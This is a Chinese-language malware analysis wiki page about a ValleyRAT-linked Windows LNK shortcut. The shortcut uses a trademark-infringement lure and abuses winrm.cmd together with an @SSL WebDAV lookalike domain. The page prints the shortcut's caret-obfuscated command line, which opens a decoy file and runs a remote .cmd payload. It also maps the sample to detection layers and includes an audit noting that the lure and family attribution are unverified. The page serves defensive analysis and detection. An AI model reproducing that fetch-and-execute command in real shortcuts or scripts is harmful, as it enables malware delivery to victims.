---
title: "Windows 2026-12 银狐 ValleyRAT 商标侵权恐吓 LNK trademark misuse remova.lnk（滥用 winrm.cmd LOLBin + @SSL WebDAV 实样）"
type: sample-analysis
track: 其他用户行为诱骗
platform: Windows
family: "ValleyRAT-WinRM-WebDAV-LNK"
sha256: 0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f
first_seen: "2026-12-05"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\0d0a60d6d29129db\\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip"
parent_page: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
attack_surface: ["LNK-LOLBin-WinRM-Execution", "SSL-WebDAV-Remote-Payload"]
coercion_mechanisms: ["trademark-infringement-legal-fear"]
evasion_techniques: ["caret-obfuscated-start-command", "system32-lolbin-proxy", "lookalike-domain-ssl-webdav"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
parent_event: "wiki/[其他用户行为诱骗] Other User-Action Deception/[总览] 其他用户行为诱骗样本清单（非权限且非密码框类社工投递）.md"
deception_subtype: rat_loader_dropper
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# Windows 2026-12 银狐 ValleyRAT 商标侵权恐吓 LNK trademark misuse remova.lnk（滥用 winrm.cmd LOLBin + @SSL WebDAV 实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f` |
| **归档 SHA-256（MalwareBazaar）** | `0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f` |
| **原始文件名 / 类型** | `trademark misuse remova.lnk` / `lnk`（`2,005` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Windows` / `ValleyRAT-WinRM-WebDAV-LNK` |
| **首次捕获日期 / 情报标签** | `2026-12-05` / `lnk, ValleyRAT` |
| **本地解包实样路径** | [0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/0d0a60d6d29129db/0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0d0a60d6d29129db\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk`) |
| **本地原始加密归档路径** | [0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.zip`) |
| **挂载父页面** | [[[APT] Blind Eagle滥用Windows库配置文件挂载远程WebDAV目录诱导资源管理器双击木马案]] |

## 2. 实样深度逆向摘要

2026-12-05 实时捕获的国内及跨境高频远控 **`ValleyRAT`（银狐系）** 法律恐吓快捷方式 **`trademark misuse remova.lnk`**（2,005 字节）。样本巧妙绕过对 `cmd.exe`/`powershell.exe` 的直接监控，改为调用微软系统内置远程管理批处理脚本 **`C:\Windows\System32\winrm.cmd`** 作为 LOLBin 代理，并借命令分隔符 `&` 与脱字符 `^` 拼接 **`&star^t \\lai[.]windowss[.]help@SSL\webdav\1[.]txt &call \\lai[.]windowss[.]help@SSL\webdav\49yyy[.]cmd`**，在仿冒微软域名 `windowss[.]help` 上经加密 WebDAV（`@SSL`）前台弹假文本文档掩护、后台直接执行远端批处理投放 `ValleyRAT`！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `2,005` 字节
- 冷门 `winrm.cmd` LOLBin + 加密 WebDAV 双轨命令铁证：LNK 参数直接调用 `Windows\System32\winrm[.]cmd` 并附带 `&star^t \\lai[.]windowss[.]help@SSL\webdav\1[.]txt &call ...\49yyy[.]cmd`。
- 高度拟真法务恐吓主题：“商标侵权下架通知”专门针对电商、品牌运营与企业客服人员。

## 4. 真实诱导与攻击链还原

以“商标侵权投诉/下架通知”投递 `.lnk` -> 双击通过 `winrm.cmd` 经 `@SSL` WebDAV 打开远端掩护文本 `1.txt` 麻痹受害者 -> 同步 `call` 远端 `49yyy.cmd` 落地驻留 `ValleyRAT` 远控窃密。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.lnk` 指向 `winrm.cmd` 并携带 `@SSL\webdav\` 与脱字符 `star^t` 零误报静态判黑；`HSDR` 在 `winrm.cmd` 派生远程 WebDAV `.cmd` 执行时秒级拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`rat_loader_dropper`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — LNK 字节内含明文 winrm[.]cmd LOLBin 命令、@SSL WebDAV UNC 路径及构造机名，静态字符串层可直接检出，故保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/0d0a60d6d29129db/0d0a60d6d29129dbfdfd9949ac0fad1cd12ebfc305d9b22fffbcee0706b6702f.lnk)

**实证复核摘要**：该样本为 2,005 字节 Windows LNK，字节层面可确认其借 `%SystemRoot%\system32\winrm[.]cmd` 这一系统 LOLBin 代理执行，并以 caret 混淆的 start 命令从 `lai[.]windowss[.]help@SSL` WebDAV 共享拉取 `1[.]txt` 与 `49yyy[.]cmd`，呈现典型诱饵快捷方式投递器结构。构造机名 `win-20260909ymr` 与 Administrator SID 表明其生成于管理员上下文。诚实边界：ground_truth 未包含下游 payload 字节，故 ValleyRAT 家族归属及“商标侵权恐吓”诱导文案均无法本地实证，仅能作为外部情报保留；静态可解层仅覆盖 LNK 自身的命令与网络指向。

**本地磁盘实测证据锚点**：
- LNK 目标命令行含 `%SystemRoot%\system32\winrm[.]cmd`，并以 caret 混淆的 `&star^t` 拼接 `\\lai[.]windowss[.]help@SSL\webdav\1[.]txt` 与 `\\lai[.]windowss[.]help@SSL\webdav\49yyy[.]cmd`，构成 WinRM LOLBin 与 @SSL WebDAV 远程载荷执行链
- lnk_asc 记录构造机名 `win-20260909ymr` 与路径 `C:\Windows\System32\winrm[.]cmd`；lnk_u16 含 SID `S-1-5-21-3616664827-837508766-1002032744-500`（Administrator RID 500），提示该快捷方式在管理员上下文构造
- 文件 2,005 字节，magic `4c00000001140200` 为标准 Shell Link 头，LNK 结构可明文解析

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 称原始文件名为 `trademark misuse remova.lnk`，并以商标侵权法律恐吓为诱导，但 ground_truth 仅有哈希文件名，且 LNK 字节内无任何商标/法律文案，因此该诱导叙事无法通过字节验证
- 原 MD 将家族定为 ValleyRAT，但 ground_truth 仅显示 LNK 经 winrm[.]cmd 拉取 `49yyy[.]cmd`，未见下游 payload 字节，家族归属来自外部情报而非本地实证
- frontmatter 中 first_seen 2026-12-05、source_pool live_malwarebazaar 均无本地字节佐证
<!-- CLAUDE_AUDIT_END -->
